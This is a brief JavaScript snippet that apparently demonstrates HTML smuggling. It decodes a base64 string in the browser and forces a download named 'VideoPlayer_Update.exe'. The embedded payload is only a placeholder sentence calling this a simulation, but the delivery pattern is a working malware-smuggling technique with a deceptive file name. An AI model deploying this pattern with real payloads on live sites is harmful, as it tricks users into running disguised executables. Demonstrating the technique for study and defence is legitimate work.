function startDownload() {

    const popup = document.getElementById("popup");
    popup.style.display = "block";

    setTimeout(() => {
        popup.style.display = "none";
    }, 2500);

    const base64Payload =
        "VGhpcyBpcyBhIHJlYWwgd29ybGQgc2ltdWxhdGlvbiBvZiBIVE1MIFNtdWdnbGluZw==";

    const decoded = atob(base64Payload);

    const blob = new Blob([decoded], { type: "application/octet-stream" });

    const link = document.createElement("a");
    link.href = URL.createObjectURL(blob);
    link.download = "VideoPlayer_Update.exe";

    document.body.appendChild(link);
    link.click();
    document.body.removeChild(link);
}